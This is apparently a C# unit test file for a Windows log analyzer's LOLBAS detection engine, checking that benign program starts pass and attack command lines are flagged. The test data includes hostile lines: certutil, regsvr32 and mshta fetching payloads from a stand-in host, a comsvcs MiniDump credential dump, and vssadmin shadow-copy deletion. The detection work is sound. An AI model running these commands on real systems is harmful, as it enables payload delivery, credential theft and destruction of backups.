using System;
using System.Collections.Generic;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>Wave 7, X2: the LOLBAS list and the correlation scenarios decide on named fields; an ordinary month gives nothing High or Critical.</summary>
    public class SessionEnginesFieldsTests
    {
        private const string Sys = @"C:\Windows\System32\";

        private static List<LolbasFinding> Lolbas(params ParsedEvent[] events) => new LolbasEngine().Analyze(events);

        private static string Shown(IEnumerable<LolbasFinding> f) => string.Join("\n", f.Select(x => $"{x.Severity} {x.BinaryName}: {x.CommandLine}"));

        [Fact]
        public void Ordinary_starts_of_the_listed_programs_are_not_findings()
        {
            var findings = Lolbas(
                Started(Sys + "msiexec.exe", @"C:\Windows\system32\msiexec.exe /V"),
                Started(Sys + "msiexec.exe", @"msiexec.exe /fa {90160000-008C-0000-1000-0000000FF1CE} /qn"),
                Started(@"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe", @"csc.exe /noconfig /fullpaths @""C:\Users\user\AppData\Local\Temp\abc\abc.cmdline""", Sys + @"WindowsPowerShell\v1.0\powershell.exe"),
                Started(Sys + "rundll32.exe", @"rundll32.exe shell32.dll,SHHelpShortcuts_RunDLL PrintersFolder"),
                SysmonStarted(Sys + "cscript.exe", @"cscript.exe C:\Windows\System32\slmgr.vbs /dli"),
                Started(Sys + "regsvr32.exe", @"regsvr32.exe /s scrobj.dll"),
                Started(Sys + "vssadmin.exe", "vssadmin.exe list shadows"),
                Started(Sys + "notepad.exe", @"notepad.exe ""C:\Users\user\Desktop\certutil -urlcache http rundll32.exe.txt"""),
                Started(@"C:\Program Files\Addin\helper.exe", "helper.exe /for winword.exe cmd.exe", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
                Started(Sys + "cmd.exe", "cmd.exe /c echo winword.exe"));
            Assert.True(findings.Count == 0, Shown(findings));
        }

        [Theory]
        [InlineData("certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.5/a.exe a.exe")]
        [InlineData("regsvr32.exe", "regsvr32.exe /s /n /u /i:http://203.0.113.5/a.sct scrobj.dll")]
        [InlineData("mshta.exe", "mshta.exe http://203.0.113.5/a.hta")]
        [InlineData("rundll32.exe", @"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\Temp\x.dmp full")]
        [InlineData("vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")]
        public void The_attacks_are_found(string program, string line)
        {
            var finding = Assert.Single(Lolbas(Translated(Started(Sys + program, line))));
            Assert.True(finding.Severity is "High" or "Critical", finding.Severity);
            Assert.Equal(program, finding.BinaryName);
            Assert.Equal(line, finding.CommandLine);
            Assert.Equal("explorer.exe", finding.ParentProcess);
        }

        [Theory]
        [InlineData(@"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", @"WindowsPowerShell\v1.0\powershell.exe")]
        [InlineData(@"C:\Windows\System32\inetsrv\w3wp.exe", "cmd.exe")]
        public void A_console_under_an_office_program_or_a_web_server_is_found(string parent, string child)
        {
            var finding = Assert.Single(Lolbas(Translated(Started(Sys + child, child, parent))));
            Assert.Equal("High", finding.Severity);
        }

        /// <summary>The same event on a German Windows: only the XML field names stay.</summary>
        private static ParsedEvent Translated(ParsedEvent e)
        {
            e.Message = "Ein neuer Prozess wurde erstellt.";
            return e;
        }
    }
}
